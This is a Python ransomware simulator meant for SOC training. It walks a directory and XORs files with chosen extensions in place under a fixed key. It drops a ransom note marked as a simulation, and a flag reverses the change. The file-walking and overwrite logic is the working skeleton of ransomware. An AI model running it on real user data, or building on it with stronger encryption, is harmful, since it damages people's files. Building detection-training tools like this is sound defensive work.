import os
import argparse

class RansomwareSimulator:
    """
    A ransomware simulator for SOC training purposes.
    Uses a weak, reversible XOR cipher to "encrypt" files.
    """

    def __init__(self, key="SOC_TRAINING_KEY"):
        """
        Initializes the simulator with a key.

        Args:
            key (str): The key for the XOR cipher.
        """
        self.key = key.encode('utf-8')
        self.target_extensions = ['.txt', '.docx', '.pdf', '.jpg', '.png']
        self.ransom_note_content = """
        Your files have been "encrypted" as part of a SOC training simulation.
        This is not a real ransomware attack.
        The purpose of this exercise is to test detection and response capabilities.
        To restore the files, use the provided decryptor tool.
        """
        self.ransom_note_filename = "RANSOM_NOTE.txt"

    def _xor_cipher(self, data):
        """
        Performs a simple XOR cipher on the given data.

        Args:
            data (bytes): The data to be encrypted or decrypted.

        Returns:
            bytes: The result of the XOR operation.
        """
        return bytes([b ^ self.key[i % len(self.key)] for i, b in enumerate(data)])

    def _process_file(self, file_path):
        """
        Reads a file, applies the XOR cipher, and writes it back.
        """
        try:
            with open(file_path, 'rb') as f:
                data = f.read()

            processed_data = self._xor_cipher(data)

            with open(file_path, 'wb') as f:
                f.write(processed_data)
            return True
        except Exception as e:
            print(f"[-] Could not process file {file_path}: {e}")
            return False

    def find_files(self, start_path):
        """
        Finds all files with target extensions in a directory.
        """
        for root, _, files in os.walk(start_path):
            for file in files:
                if any(file.endswith(ext) for ext in self.target_extensions):
                    yield os.path.join(root, file)
            if self.ransom_note_filename in files and self.decrypt:
                yield os.path.join(root, self.ransom_note_filename)

    def crypt_directory(self, start_path, decrypt=False):
        """
        Encrypts or decrypts a directory.
        """
        self.decrypt = decrypt
        if decrypt:
            print(f"[+] Starting decryption of {start_path}...")
        else:
            print(f"[+] Starting encryption of {start_path}...")

        for file_path in self.find_files(start_path):
            if decrypt and file_path.endswith(self.ransom_note_filename):
                try:
                    os.remove(file_path)
                    print(f"[*] Removed ransom note: {file_path}")
                except Exception as e:
                    print(f"[-] Could not remove ransom note {file_path}: {e}")
            else:
                if self._process_file(file_path):
                    action = "Decrypted" if decrypt else "Encrypted"
                    print(f"[*] {action}: {file_path}")

        if not decrypt:
            for root, _, _ in os.walk(start_path):
                note_path = os.path.join(root, self.ransom_note_filename)
                with open(note_path, 'w') as f:
                    f.write(self.ransom_note_content)
                print(f"[*] Dropped ransom note in: {root}")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description="Ransomware Simulator for SOC Training")
    parser.add_argument("directory", help="The directory to encrypt or decrypt.")
    parser.add_argument("--decrypt", action="store_true", help="Decrypt the files instead of encrypting.")
    args = parser.parse_args()

    simulator = RansomwareSimulator()
    simulator.crypt_directory(args.directory, decrypt=args.decrypt)
